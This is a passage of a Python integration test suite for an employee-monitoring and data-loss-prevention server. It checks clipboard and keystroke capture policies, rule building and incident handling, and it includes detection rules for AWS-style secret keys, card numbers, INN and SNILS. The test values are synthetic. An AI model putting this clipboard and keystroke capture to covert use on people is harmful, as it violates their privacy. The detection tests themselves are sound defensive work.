    call("PUT", put, actor="admin", status=409, data={"name": "Пилот", "parent": "Пилот"})
    groups = {entry["name"]: entry["parent"] for entry in call("GET", put, actor="admin")}
    expect(groups["Пилот"] == "Эксплуатация" and groups["Эксплуатация/Без связи"] is None,
           "hierarchy changes only through an explicit parent")
    for group, hostname in (("Эксплуатация", "hierarchy-parent"), ("Пилот", "hierarchy-child"),
                            ("Эксплуатация/Без связи", "hierarchy-independent")):
        token = call("POST", "/enrollment-tokens", actor="admin", data={"group": group})["token"]
        device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname=hostname))
        if hostname == "hierarchy-child":
            child_key = device["deviceToken"]
    call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["hardware-inventory"],
         group="Эксплуатация", applications=[], description="Parent inventory"))
    inherited = call("GET", "/device/policy", key=child_key)
    expect(inherited["group"] == "Эксплуатация" and "hardware-inventory" in inherited["categories"],
           "a child group inherits the nearest ancestor policy instead of the global one")
    exact = call("GET", params("/fleet/devices", group="Эксплуатация"), actor="admin")
    tree = call("GET", params("/fleet/devices", group="Эксплуатация", includeDescendants="true"), actor="admin")
    expect([entry["hostname"] for entry in exact["items"]] == ["hierarchy-parent"], "exact fleet group is the default")
    expect({entry["hostname"] for entry in tree["items"]} == {"hierarchy-parent", "hierarchy-child"},
           "descendant fleet filter follows explicit group links")
    call("PUT", put, actor="admin", status=204, data={"name": "Пилот"})
    detached = call("GET", params("/fleet/devices", group="Эксплуатация", includeDescendants="true"), actor="admin")
    expect([entry["hostname"] for entry in detached["items"]] == ["hierarchy-parent"], "detaching a group updates the tree")


def verify_rule_builder_and_incidents(call, enrollment):
    group = "Rule Builder Trial"
    sid = "S-1-5-21-1-2-3-1000"
    token = call("POST", "/enrollment-tokens", actor="admin", data={"group": group, "minutes": 5})["token"]
    device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname="rule-builder-client"))
    key = device["deviceToken"]
    call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["clipboard"], applications=[],
         group=group, description="Clipboard policy"))
    delivered = call("GET", "/device/policy", key=key)
    expect("clipboard" in delivered["categories"], "clipboard category is delivered to the Windows agent")

    presets = call("GET", "/rules/presets", actor="admin")
    expect(any(item["key"] == "clipboard-secret" and item["category"] == "clipboard" for item in presets),
           "rule presets are available")
    call("GET", "/rules/presets", actor="analyst", status=403)
    call("POST", "/rules/simulate", actor="analyst", status=403,
         data=dict(label="Forbidden draft", category="clipboard", field="clipboardText", mode="contains", pattern="x",
                   severity="low", effect="detect"))

    rule_all = call("POST", "/rules", actor="admin", data=dict(
        label="Clipboard secret all", category="clipboard", field="clipboardText", mode="regex",
        pattern=r"AKIA[0-9A-Z]{16}", conditions=[dict(field="action", mode="equals", pattern="text-copied")],
        severity="high", effect="detect", logic="all", group="Synthetic group",
        description="Synthetic clipboard description"))
    rule_any = call("POST", "/rules", actor="admin", data=dict(
        label="Clipboard any", category="clipboard", field="clipboardText", mode="equals", pattern="does-not-match",
        conditions=[dict(field="action", mode="equals", pattern="text-copied")],
        severity="medium", effect="detect", logic="any"))
    rule_none = call("POST", "/rules", actor="admin", data=dict(
        label="Clipboard all mismatch", category="clipboard", field="clipboardText", mode="equals", pattern="does-not-match",
        conditions=[dict(field="action", mode="equals", pattern="text-copied")],
        severity="low", effect="detect", logic="all"))
    listed = {item["id"]: item for item in call("GET", "/rules", actor="admin")}
    expect(listed[rule_all["id"]]["logic"] == "all" and listed[rule_all["id"]]["group"] == "Synthetic group" and
           listed[rule_all["id"]]["description"] == "Synthetic clipboard description" and
           listed[rule_all["id"]]["conditions"][0]["field"] == "action",
           "rule builder stores logic, group, description and extra conditions")
    call("POST", "/rules", actor="admin", status=400, data=dict(
        label="Invalid clipboard field", category="application", field="clipboardText", mode="contains", pattern="x",
        severity="low", effect="detect"))
    call("POST", "/rules", actor="admin", status=400, data=dict(
        label="Too many conditions", category="clipboard", field="clipboardText", mode="contains", pattern="x",
        conditions=[dict(field="action", mode="contains", pattern="x")] * 8, severity="low", effect="detect"))

    now = dt.datetime.now(dt.timezone.utc)

    def clipboard_event(text="Synthetic AKIA1234567890ABCDEF", application="notepad.exe"):
        return dict(id=str(uuid.uuid4()), occurredAt=now.isoformat(), category="clipboard",
                    source="windows-clipboard", account=sid, session="2", action="text-copied",
                    result="observed", context={"application": application, "clipboardText": text})

    valid = clipboard_event()
    discarded = [
        dict(clipboard_event(), id=str(uuid.uuid4()), context={"application": "notepad.exe", "clipboardText": "text",
                                                                 "eventId": "9999"}),
        dict(clipboard_event("bad\u0003text"), id=str(uuid.uuid4())),
        dict(clipboard_event(), id=str(uuid.uuid4()), source="windows-ai"),
        dict(clipboard_event(), id=str(uuid.uuid4()), context={"clipboardText": "text"}),
    ]
    result = call("POST", "/device/events", key=key, data={"events": [valid, *discarded]})
    expect(result == {"accepted": 1, "discarded": 4, "duplicates": 0},
           "clipboard event validation accepts the exact schema and discards invalid records")
    rows = call("GET", params("/events", deviceId=device["deviceId"], category="clipboard"), actor="analyst")
    expect(len(rows) == 1 and rows[0]["id"] == valid["id"] and
           rows[0]["context"] == {"application": "notepad.exe", "clipboardText": valid["context"]["clipboardText"]},
           "clipboard event is stored with its application and text")
    coverage = call("GET", params("/events/coverage/" + device["deviceId"],
                    **{"from": (now - dt.timedelta(minutes=1)).isoformat(),
                       "to": (now + dt.timedelta(minutes=1)).isoformat()}), actor="analyst")
    expect(any(row["source"] == "clipboard" and row["count"] == 1 for row in coverage["sources"]),
           "clipboard events appear in source coverage")

    incidents = call("GET", params("/incidents", eventId=valid["id"]), actor="analyst")
    incident_rules = {row["ruleId"] for row in incidents}
    expect(incident_rules == {rule_all["id"], rule_any["id"]} and rule_none["id"] not in incident_rules,
           "rule logic all/any controls incident creation")
    call("DELETE", "/fleet/devices/" + device["deviceId"], actor="owner", status=409)

    for data, expected in (
        (dict(label="Draft all", category="clipboard", field="clipboardText", mode="regex",
              pattern=r"AKIA[0-9A-Z]{16}", conditions=[dict(field="action", mode="equals", pattern="text-copied")],
              severity="high", effect="detect", logic="all"), rule_all["id"]),
        (dict(label="Draft any", category="clipboard", field="clipboardText", mode="equals", pattern="does-not-match",
              conditions=[dict(field="action", mode="equals", pattern="text-copied")],
              severity="medium", effect="detect", logic="any"), rule_any["id"]),
    ):
        simulated = call("POST", params("/rules/simulate",
            **{"from": (now - dt.timedelta(minutes=1)).isoformat(),
               "to": (now + dt.timedelta(minutes=1)).isoformat(), "limit": 100}), actor="admin", data=data)
        expect(simulated["matched"] >= 1 and any(row["id"] == valid["id"] for row in simulated["samples"]),
               "rule simulation finds the matching clipboard event without saving a rule")
    simulated_none = call("POST", params("/rules/simulate",
        **{"from": (now - dt.timedelta(minutes=1)).isoformat(),
           "to": (now + dt.timedelta(minutes=1)).isoformat(), "limit": 100}), actor="admin",
        data=dict(label="Draft mismatch", category="clipboard", field="clipboardText", mode="equals",
                  pattern="does-not-match", conditions=[dict(field="action", mode="equals", pattern="text-copied")],
                  severity="low", effect="detect", logic="all"))
    expect(simulated_none["matched"] == 0, "all-conditions simulation excludes partial matches")

    incident = next(row for row in incidents if row["ruleId"] == rule_all["id"])
    other_incident = next(row for row in incidents if row["ruleId"] == rule_any["id"])
    call("POST", f"/incidents/{incident['id']}/status", actor="analyst", status=204,
         data={"status": "review", "assignee": "ИБ-аналитик", "resolution": "Проверено вручную",
               "priority": "critical", "group": "Synthetic queue"})
    updated = next(row for row in call("GET", params("/incidents", eventId=valid["id"]), actor="analyst")
                   if row["id"] == incident["id"])
    expect(updated["status"] == "review" and updated["assignee"] == "ИБ-аналитик" and
           updated["resolution"] == "Проверено вручную" and updated["priority"] == "critical" and
           updated["group"] == "Synthetic queue" and updated["updatedAt"] and not updated["closedAt"],
           "incident stores assignee, resolution, priority and group")
    call("POST", f"/incidents/{incident['id']}/comments", actor="analyst", status=204,
         data={"text": "Синтетический комментарий по инциденту"})
    call("POST", f"/incidents/{incident['id']}/comments", actor="analyst", status=400, data={"text": "  "})
    call("POST", f"/incidents/{uuid.uuid4()}/comments", actor="analyst", status=404, data={"text": "Нет инцидента"})
    commented = next(row for row in call("GET", params("/incidents", eventId=valid["id"]), actor="analyst")
                     if row["id"] == incident["id"])
    expect(len(commented["comments"]) == 1 and commented["comments"][0]["body"] == "Синтетический комментарий по инциденту" and
           commented["comments"][0]["author"], "incident comments are stored with their author")
    call("POST", f"/incidents/{incident['id']}/status", actor="analyst", status=204, data={"status": "resolved"})
    resolved = next(row for row in call("GET", params("/incidents", eventId=valid["id"]), actor="analyst")
                    if row["id"] == incident["id"])
    expect(resolved["status"] == "resolved" and resolved["closedAt"] and resolved["resolution"] == "Проверено вручную",
           "resolving an incident records the close time and keeps the resolution")
    call("POST", f"/incidents/{incident['id']}/status", actor="analyst", status=204, data={"status": "new"})
    reopened = next(row for row in call("GET", params("/incidents", eventId=valid["id"]), actor="analyst")
                    if row["id"] == incident["id"])
    expect(reopened["status"] == "new" and not reopened["closedAt"], "reopening an incident clears the close time")
    incident_ids = [incident["id"], other_incident["id"]]
    bulk = call("POST", "/incidents/bulk", actor="analyst",
                data={"ids": incident_ids, "action": "priority", "value": "high"})
    expect(bulk["updated"] == 2, "bulk incident priority update")
    call("POST", "/incidents/bulk", actor="analyst", data={"ids": incident_ids, "action": "group", "value": "Queue B"})
    bulk_rows = call("GET", params("/incidents", eventId=valid["id"]), actor="analyst")
    expect(all(row["priority"] == "high" and row["group"] == "Queue B" for row in bulk_rows),
           "bulk incident priority and group persisted")
    call("POST", "/incidents/bulk", actor="analyst", status=400, data={"ids": [], "action": "status", "value": "new"})
    stats = call("GET", "/incidents/stats", actor="analyst")
    expect(stats["total"] >= 2 and stats["open"] >= 2 and
           any(row["key"] == "high" and row["count"] >= 2 for row in stats["byPriority"]),
           "incident summary statistics")
    call("POST", f"/incidents/{other_incident['id']}/archive", actor="analyst", status=204)
    active = call("GET", params("/incidents", eventId=valid["id"]), actor="analyst")
    archive = call("GET", params("/incidents", eventId=valid["id"], archived="true"), actor="analyst")
    expect({row["id"] for row in active} == {incident["id"]} and
           {row["id"] for row in archive} == {other_incident["id"]}, "incident archive hides from active list")
    call("POST", f"/incidents/{other_incident['id']}/restore", actor="analyst", status=204)
    restored = call("GET", params("/incidents", eventId=valid["id"]), actor="analyst")
    expect({row["id"] for row in restored} == set(incident_ids), "incident restore returns it to active list")

    call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["session"], applications=[],
         group=group, description="Clipboard stopped"))
    stopped = call("POST", "/device/events", key=key,
                   data={"events": [clipboard_event()]})
    expect(stopped == {"accepted": 0, "discarded": 1, "duplicates": 0},
           "clipboard events are rejected after disabling the category in policy")
    for rule in (rule_all, rule_any, rule_none):
        call("POST", "/rules/" + rule["id"] + "/disable", actor="admin", status=204)


def verify_reports_notifications_and_retention(call):
    now = dt.datetime.now(dt.timezone.utc)
    window = {"from": (now - dt.timedelta(hours=2)).isoformat(), "to": (now + dt.timedelta(minutes=5)).isoformat()}
    presets = call("GET", "/reports/presets", actor="analyst")
    expect(any(item["kind"] == "worktime" for item in presets), "report presets are available")
    call("GET", "/reports/presets", actor="admin", status=403)
    call("GET", "/reports/definitions", actor="owner", status=200)
    smtp = call("POST", "/integrations", actor="admin", data={"name": "Reports SMTP", "kind": "smtp",
        "endpoint": "smtp://smtp.example.test", "username": "", "password": "",
        "scope": "reports@example.test", "target": "owner@example.test"})
    bad = dict(name="Invalid report", kind="events", filters={}, groupBy="", periodDays=7, scheduleKind="none")
    call("POST", "/reports/definitions", actor="analyst", status=400, data=dict(bad, kind="unknown"))
    call("POST", "/reports/definitions", actor="analyst", status=400, data=dict(bad, groupBy="day"))
    call("POST", "/reports/definitions", actor="analyst", status=400, data=dict(bad, periodDays=0))
    call("POST", "/reports/definitions", actor="analyst", status=400,
         data=dict(bad, scheduleKind="daily", recipients="", integrationId=None))
    call("POST", "/reports/definitions", actor="analyst", status=400,
         data=dict(bad, scheduleKind="daily", recipients="bad-address", integrationId=smtp["id"]))
    call("POST", "/reports/definitions", actor="admin", status=403, data=bad)
    created = []
    for name, kind, group_by, filters, period in (
        ("Synthetic events report", "events", "", {"category": "clipboard"}, 7),
        ("Synthetic activity report", "activity", "category", {}, 7),
        ("Synthetic worktime report", "worktime", "account", {}, 7),
        ("Synthetic incidents report", "incidents", "status", {}, 30),
    ):
        body = dict(name=name, description="Synthetic saved report", kind=kind, filters=filters, groupBy=group_by,
                    periodDays=period, scheduleKind="none", scheduleTime="08:00", scheduleWeekday=1,
                    recipients="", integrationId=None)
        made = call("POST", "/reports/definitions", actor="analyst", data=body)
        created.append(made["id"])
        if kind == "events":
            result = call("GET", params(f"/reports/definitions/{made['id']}/run", format="json", **window), actor="analyst")
            expect(result["columns"][0] == "Время UTC" and len(result["columns"]) == 7 and
                   any(row[3] == "Буфер обмена" for row in result["rows"]),
                   "saved events report preview includes clipboard events")
            csv_data = call("GET", params(f"/reports/definitions/{made['id']}/run", format="csv", **window),
                            actor="analyst", binary=True)
            expect(csv_data.startswith(b"\xef\xbb\xbf") and "Время UTC".encode() in csv_data, "saved report CSV export")
            html_data = call("GET", params(f"/reports/definitions/{made['id']}/run", format="html", **window),
                             actor="analyst", binary=True)
            expect(b"<table>" in html_data and name.encode() in html_data, "saved report HTML export")
        elif kind == "activity":
            result = call("GET", params(f"/reports/definitions/{made['id']}/run", format="json", **window), actor="analyst")
            expect(result["columns"] == ["Категория", "Событий"] and
                   any(row[0] == "Буфер обмена" and int(row[1]) >= 1 for row in result["rows"]),
                   "saved activity report groups by category")
        elif kind == "worktime":
            result = call("GET", params(f"/reports/definitions/{made['id']}/run", format="json", **window), actor="analyst")
            expect(result["columns"] == ["Пользователь", "Активность", "Простой"] and len(result["rows"]) >= 1 and
                   any(row[1] != "0 мин" or row[2] != "0 мин" for row in result["rows"]),
                   "saved worktime report summarizes observations")
        else:
            result = call("GET", params(f"/reports/definitions/{made['id']}/run", format="json", **window), actor="analyst")
            expect(result["columns"] == ["Статус", "Инцидентов"] and
                   any(row[0] == "Новый" and int(row[1]) >= 1 for row in result["rows"]),
                   "saved incidents report groups by status")
    listed = call("GET", "/reports/definitions", actor="analyst")
    expect({row["id"] for row in listed} >= set(created), "saved report definitions are listed")
    updated = call("PATCH", f"/reports/definitions/{created[0]}", actor="analyst", status=204,
        data=dict(name="Synthetic scheduled report", description="Scheduled", kind="events",
                  filters={"category": "clipboard"}, groupBy="", periodDays=7, scheduleKind="daily",
                  scheduleTime="09:30", scheduleWeekday=1, recipients="a@example.test; b@example.test",
                  integrationId=smtp["id"]))
    scheduled = next(row for row in call("GET", "/reports/definitions", actor="analyst")
                     if row["id"] == created[0])
    expect(scheduled["name"] == "Synthetic scheduled report" and scheduled["recipients"] == "a@example.test, b@example.test" and
           scheduled["nextRunAt"] and scheduled["scheduleTime"] == "09:30", "saved report schedule is stored")
    call("PATCH", f"/reports/definitions/{created[0]}", actor="analyst", status=400,
         data=dict(name="Bad schedule", kind="events", filters={}, groupBy="", periodDays=7,
                   scheduleKind="daily", recipients="", integrationId=smtp["id"]))
    call("POST", f"/reports/definitions/{uuid.uuid4()}/send", actor="analyst", status=404)
    for report_id in created:
        call("DELETE", f"/reports/definitions/{report_id}", actor="analyst", status=204)
    call("DELETE", f"/reports/definitions/{created[0]}", actor="analyst", status=404)
    call("DELETE", f"/integrations/{smtp['id']}", actor="admin", status=204)

    notification_data = call("GET", "/notifications?limit=50", actor="analyst")
    unread = [item for item in notification_data["items"] if not item["read"]]
    expect(notification_data["unread"] >= 1 and any(item["kind"] == "incident" for item in unread),
           "incident notifications are listed")
    call("GET", "/notifications", actor="admin", status=403)
    first = unread[0]
    call("POST", f"/notifications/{first['id']}/read", actor="analyst", status=204)
    after = call("GET", "/notifications?limit=50", actor="analyst")
    expect(after["unread"] == notification_data["unread"] - 1 and
           any(item["id"] == first["id"] and item["read"] for item in after["items"]),
           "notification read state is recorded")
    call("POST", f"/notifications/{uuid.uuid4()}/read", actor="analyst", status=404)
    call("POST", "/notifications/read-all", actor="analyst", status=204)
    expect(call("GET", "/notifications?limit=1", actor="analyst")["unread"] == 0, "all notifications marked read")

    call("GET", "/retention-rules", actor="admin", status=200)
    call("GET", "/retention-rules", actor="analyst", status=403)
    for bad_rule in (dict(name="Bad", category="unknown", days=30),
                     dict(name="Bad", category="clipboard", days=0),
                     dict(name="Bad", category="clipboard", days=3651)):
        call("POST", "/retention-rules", actor="admin", status=400, data=bad_rule)
    rule = call("POST", "/retention-rules", actor="admin",
                data=dict(name="Clipboard 30 days", category="clipboard", days=30, enabled=True))
    upsert = call("POST", "/retention-rules", actor="admin",
                  data=dict(name="Clipboard 45 days", category="clipboard", days=45, enabled=True))
    expect(upsert["id"] == rule["id"], "retention rule upserts by category")
    listed_rules = call("GET", "/retention-rules", actor="admin")
    expect(any(row["id"] == rule["id"] and row["days"] == 45 and row["name"] == "Clipboard 45 days"
               for row in listed_rules), "retention rule stores per-category period")
    call("PATCH", f"/retention-rules/{rule['id']}", actor="admin", status=204,
         data=dict(name="Clipboard 60 days", category="clipboard", days=60, enabled=False))
    updated_rule = next(row for row in call("GET", "/retention-rules", actor="admin") if row["id"] == rule["id"])
    expect(updated_rule["days"] == 60 and not updated_rule["enabled"], "retention rule update")
    call("DELETE", f"/retention-rules/{rule['id']}", actor="admin", status=204)
    expect(not any(row["id"] == rule["id"] for row in call("GET", "/retention-rules", actor="admin")),
           "retention rule removal")


def verify_detectors_and_presets(call, enrollment):
    presets = call("GET", "/policies/presets", actor="admin")
    expect(len(presets) >= 3 and all(item["categories"] for item in presets), "policy presets are available")
    call("GET", "/policies/presets", actor="analyst", status=403)
    rule_presets = call("GET", "/rules/presets", actor="admin")
    expect(any(item["key"] == "clipboard-bank-card" and item["mode"] == "detector" for item in rule_presets),
           "built-in detector rule presets are available")
    group = "Detector Trial"
    token = call("POST", "/enrollment-tokens", actor="admin", data={"group": group, "minutes": 5})["token"]
    device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname="detector-client"))
    call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["clipboard"], applications=[],
         group=group, description="Detector clipboard policy"))
    call("POST", "/rules", actor="admin", status=400, data=dict(label="Unknown detector", category="clipboard",
         field="clipboardText", mode="detector", pattern="not-a-detector", severity="low", effect="detect"))
    card_rule = call("POST", "/rules", actor="admin", data=dict(label="Card detector", category="clipboard",
        field="clipboardText", mode="detector", pattern="bank-card", severity="high", effect="detect"))
    inn_rule = call("POST", "/rules", actor="admin", data=dict(label="INN detector", category="clipboard",
        field="clipboardText", mode="detector", pattern="ru-inn", severity="medium", effect="detect"))
    snils_rule = call("POST", "/rules", actor="admin", data=dict(label="SNILS detector", category="clipboard",
        field="clipboardText", mode="detector", pattern="ru-snils", severity="medium", effect="detect"))
    now = dt.datetime.now(dt.timezone.utc)

    def event(text):
        return dict(id=str(uuid.uuid4()), occurredAt=now.isoformat(), category="clipboard", source="windows-clipboard",
                    account="S-1-5-21-1-2-3-1000", session="2", action="text-copied", result="observed",
                    context={"application": "notepad.exe", "clipboardText": text})

    valid_card = event("Оплата картой 4111 1111 1111 1111")
    invalid_card = event("Число 4111 1111 1111 1112")
    valid_inn = event("ИНН организации 7707083893")
    invalid_inn = event("ИНН организации 7707083894")
    valid_snils = event("СНИЛС 112-233-445 95")
    invalid_snils = event("СНИЛС 112-233-445 96")
    batch = [valid_card, invalid_card, valid_inn, invalid_inn, valid_snils, invalid_snils]
    result = call("POST", "/device/events", key=device["deviceToken"], data={"events": batch})
    expect(result["accepted"] == 6, f"detector clipboard events accepted: {result}")
    for good, rule, label in ((valid_card, card_rule, "card"), (valid_inn, inn_rule, "INN"), (valid_snils, snils_rule, "SNILS")):
        hits = call("GET", params("/incidents", eventId=good["id"]), actor="analyst")
        expect(any(row["ruleId"] == rule["id"] for row in hits), f"{label} detector rule matched")
    for bad in (invalid_card, invalid_inn, invalid_snils):
        hits = call("GET", params("/incidents", eventId=bad["id"]), actor="analyst")
        expect(not hits, "invalid detector checksum does not create an incident")
    for rule in (card_rule, inn_rule, snils_rule):
        call("POST", "/rules/" + rule["id"] + "/disable", actor="admin", status=204)


def verify_keyboard_policy(call, enrollment):
    for bad in (
        dict(enabled=True, categories=["keyboard"], applications=[], keyboardApplications=["notepad.exe", "*"],
             description="Wildcard mixed with application"),
        dict(enabled=True, categories=["keyboard"], applications=[], keyboardExcludedApplications=["*"],
             description="All applications excluded"),
        dict(enabled=True, categories=["keyboard"], applications=[], keyboardApplications=["notepad.exe"],
             keyboardExcludedApplications=["NOTEPAD.exe"], description="Overlapping keyboard application"),
        dict(enabled=True, categories=["keyboard"], applications=[],
             keyboardApplications=["app%d.exe" % index for index in range(101)], description="Too many keyboard applications"),
    ):
        call("POST", "/policies", actor="admin", status=400, data=bad)
    default_policy = call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["keyboard"],
        applications=[], description="Keyboard policy defaults"))
    expect(default_policy["keyboardApplications"] == ["*"] and default_policy["keyboardExcludedApplications"] == [],
           "keyboard policy defaults are applied for legacy payloads")
    policy = call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["keyboard"], applications=[],
        keyboardApplications=["notepad.exe", "WINWORD.EXE"], keyboardExcludedApplications=["keepass.exe"],
        description="Keyboard input in approved applications"))
    expect([item.lower() for item in policy["keyboardApplications"]] == ["notepad.exe", "winword.exe"] and
           policy["keyboardExcludedApplications"] == ["keepass.exe"], "keyboard filters are normalized")
    audit = call("GET", "/audit?action=configure_keyboard_policy&limit=1", actor="owner")
    expect(audit and audit[0]["target"] == str(policy["version"]), "keyboard policy changes are audited")
    token = call("POST", "/enrollment-tokens", actor="admin", data={"minutes": 5})["token"]
    device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname="keyboard-policy-client"))
    delivered = call("GET", "/device/policy", key=device["deviceToken"])
    expect([item.lower() for item in delivered["keyboardApplications"]] == ["notepad.exe", "winword.exe"] and
           delivered["keyboardExcludedApplications"] == ["keepass.exe"], "keyboard filters are delivered to the agent")
    now = dt.datetime.now(dt.timezone.utc)
    event = dict(id=str(uuid.uuid4()), occurredAt=now.isoformat(), category="keyboard", source="windows-keyboard",
                 account="S-1-5-21-1-2-3-1000", session="2", action="keys-recorded", result="observed",
                 context={"application": "notepad.exe", "keyboardText": "Synthetic keyboard policy text"})
    accepted = call("POST", "/device/events", key=device["deviceToken"], data={"events": [event]})
    expect(accepted["accepted"] == 1, "keyboard policy event accepted")
    coverage = call("GET", params("/events/coverage/" + device["deviceId"],
        **{"from": (now - dt.timedelta(minutes=1)).isoformat(), "to": (now + dt.timedelta(minutes=1)).isoformat()}),
        actor="analyst")
    expect(any(row["source"] == "keyboard" and row["count"] == 1 for row in coverage["sources"]),
           "keyboard events appear in source coverage")
    call("POST", "/devices/" + device["deviceId"] + "/revoke", actor="admin", status=204)


def verify_api_and_webhooks(call, enrollment, ca_path):
    settings = call("GET", "/settings", actor="admin")
    expect(settings.get("apiEnabled") is False, "public API is disabled by default")
    common = {key: settings[key] for key in ("organization", "timezone", "retentionDays",
                                             "screenshotRetentionDays", "aiRetentionDays", "publicOrigin")}
    call("POST", "/api-keys", actor="analyst", status=403, data={"name": "Forbidden", "scopes": ["events.read"]})
    call("POST", "/api-keys", actor="admin", status=400, data={"name": "No scopes", "scopes": []})
    call("POST", "/api-keys", actor="admin", status=400, data={"name": "Bad scope", "scopes": ["unknown.scope"]})
    key = call("POST", "/api-keys", actor="admin", data={"name": "Synthetic API key",
        "scopes": ["events.read", "incidents.read", "reports.read"]})
    expect(len(key["token"]) == 64 and key["prefix"] == key["token"][:8], "API key token issued once")
    keys = call("GET", "/api-keys", actor="admin")
    expect(any(row["id"] == key["id"] and row["prefix"] == key["prefix"] and row["enabled"] for row in keys) and
           "token" not in json.dumps(keys), "API key list hides secret token")
    token = key["token"]
    call("GET", "/public/events", key=token, status=403)
    call("PATCH", "/settings", actor="admin", data=dict(common, apiEnabled=True))
    expect(call("GET", "/settings", actor="admin")["apiEnabled"] is True, "public API can be enabled explicitly")
    now = dt.datetime.now(dt.timezone.utc)
    events = call("GET", params("/public/events", limit=5,
        **{"from": (now - dt.timedelta(hours=2)).isoformat(), "to": (now + dt.timedelta(minutes=5)).isoformat()}),
        key=token)
    expect(isinstance(events, list) and len(events) >= 1 and "id" in events[0], "public events API returns timeline")
    incidents = call("GET", "/public/incidents?limit=5", key=token)
    expect(isinstance(incidents, list) and len(incidents) >= 1 and "status" in incidents[0],
           "public incidents API returns incidents")
    report = call("POST", "/reports/definitions", actor="analyst", data=dict(name="API report", description="",
        kind="events", filters={"category": "clipboard"}, groupBy="", periodDays=7, scheduleKind="none"))
    report_json = call("GET", f"/public/reports/{report['id']}/run?format=json", key=token)
    expect(report_json["columns"][0] == "Время UTC" and isinstance(report_json["rows"], list),
           "public report API runs saved report")
    report_csv = call("GET", f"/public/reports/{report['id']}/run?format=csv", key=token, binary=True)
    expect(report_csv.startswith(b"\xef\xbb\xbf"), "public report API exports CSV")
    narrow = call("POST", "/api-keys", actor="admin", data={"name": "Events only", "scopes": ["events.read"]})
    call("GET", "/public/incidents", key=narrow["token"], status=403)
    call("GET", "/public/events", key="0" * 64, status=401)
    call("DELETE", f"/api-keys/{key['id']}", actor="admin", status=204)
    call("GET", "/public/events", key=token, status=401)
    call("DELETE", f"/api-keys/{narrow['id']}", actor="admin", status=204)
    call("DELETE", f"/reports/definitions/{report['id']}", actor="analyst", status=204)
    audit = call("GET", "/audit?action=create_api_key&limit=2", actor="owner")
    expect(len(audit) >= 1, "API key creation is audited")

    group = "Webhook Trial"
    token = call("POST", "/enrollment-tokens", actor="admin", data={"group": group, "minutes": 5})["token"]
    device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname="webhook-client"))
    call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["clipboard"], applications=[],
         group=group, description="Webhook clipboard policy"))
    ca_pem = pathlib.Path(ca_path).read_text()
    call("POST", "/integrations", actor="admin", status=400, data={"name": "Bad syslog CA", "kind": "syslog",
         "endpoint": "tls://syslog.example.test:6514", "username": "", "password": "", "scope": "", "target": "",
         "caPem": "not a certificate"})
    call("POST", "/integrations", actor="admin", status=400, data={"name": "Webhook CA rejected", "kind": "webhook",
         "endpoint": "https://hooks.example.test/hook", "username": "", "password": "Synthetic webhook secret 123",
         "scope": "", "target": "", "caPem": ca_pem})
    syslog_ca = call("POST", "/integrations", actor="admin", data={"name": "Synthetic syslog CEF", "kind": "syslog",
         "endpoint": "tls://syslog.example.test:6514", "username": "", "password": "", "scope": "", "target": "",
         "caPem": ca_pem})
    expect(any(row["id"] == syslog_ca["id"] and row["kind"] == "syslog" for row in call("GET", "/integrations", actor="admin")),
           "syslog integration with private CA is stored")
    call("DELETE", f"/integrations/{syslog_ca['id']}", actor="admin", status=204)
    call("POST", "/integrations", actor="admin", status=400, data={"name": "Short secret", "kind": "webhook",
         "endpoint": "https://hooks.example.test/hook", "username": "", "password": "short", "scope": "", "target": ""})
    webhook = call("POST", "/integrations", actor="admin", data={"name": "Synthetic webhook", "kind": "webhook",
         "endpoint": "https://hooks.example.test/hook", "username": "", "password": "Synthetic webhook secret 123",
         "scope": "", "target": ""})
    listed = call("GET", "/integrations", actor="admin")
    expect(any(row["id"] == webhook["id"] and row["kind"] == "webhook" for row in listed), "webhook integration listed")
    rule = call("POST", "/rules", actor="admin", data=dict(label="Webhook trigger rule", category="clipboard",
        field="clipboardText", mode="contains", pattern="Synthetic webhook token", severity="medium", effect="detect"))
    event = dict(id=str(uuid.uuid4()), occurredAt=now.isoformat(), category="clipboard", source="windows-clipboard",
                 account="S-1-5-21-1-2-3-1000", session="2", action="text-copied", result="observed",
                 context={"application": "notepad.exe", "clipboardText": "Synthetic webhook token"})
    expect(call("POST", "/device/events", key=device["deviceToken"], data={"events": [event]})["accepted"] == 1,
           "webhook test event accepted")
    deliveries = call("GET", f"/webhook-deliveries?integrationId={webhook['id']}", actor="admin")
    expect(isinstance(deliveries, list) and any(row["eventType"] == "incident.created" and
           row["integrationName"] == "Synthetic webhook" for row in deliveries),
           "incident creation enqueues webhook delivery")
    call("POST", "/webhook-deliveries/999999/retry", actor="admin", status=404)
    call("POST", "/rules/" + rule["id"] + "/disable", actor="admin", status=204)
    call("DELETE", f"/integrations/{webhook['id']}", actor="admin", status=204)
    call("PATCH", "/settings", actor="admin", data=dict(common, apiEnabled=False))
    expect(call("GET", "/settings", actor="admin")["apiEnabled"] is False, "public API disabled again")


def verify_skud(call):
    password = "Synthetic smoke password 2026"
    call("POST", "/skud/import", actor="analyst", status=403,
         data={"content": "2026-12-19T08:00:00Z,КПП-1,CARD-1001\n"})
    call("POST", "/users", actor="owner", data=dict(username="skud-user", password=password, role="analyst",
                                                   passNumber="card-1001"))
    users = call("GET", "/users", actor="owner")
    user = next(row for row in users if row["username"] == "skud-user")
    expect(user["passNumber"] == "CARD-1001", "user pass number is stored uppercased")
    call("POST", "/users", actor="owner", data=dict(username="skud-other", password=password, role="analyst",
                                                   passNumber="CARD-1001"), status=409)
    other = call("POST", "/users", actor="owner",
                 data=dict(username="skud-second", password=password, role="analyst"))
    users = call("GET", "/users", actor="owner")
    second = next(row for row in users if row["username"] == "skud-second")
    call("PATCH", f"/users/{second['id']}", actor="owner", data={"passNumber": "card-1001"}, status=409)
    call("PATCH", f"/users/{second['id']}", actor="owner", data={"passNumber": "CARD 1002"}, status=400)
    call("PATCH", f"/users/{second['id']}", actor="owner", status=204, data={"passNumber": "card-2002"})
    users = call("GET", "/users", actor="owner")
    expect(next(row for row in users if row["id"] == second["id"])["passNumber"] == "CARD-2002",
           "user pass number can be updated")
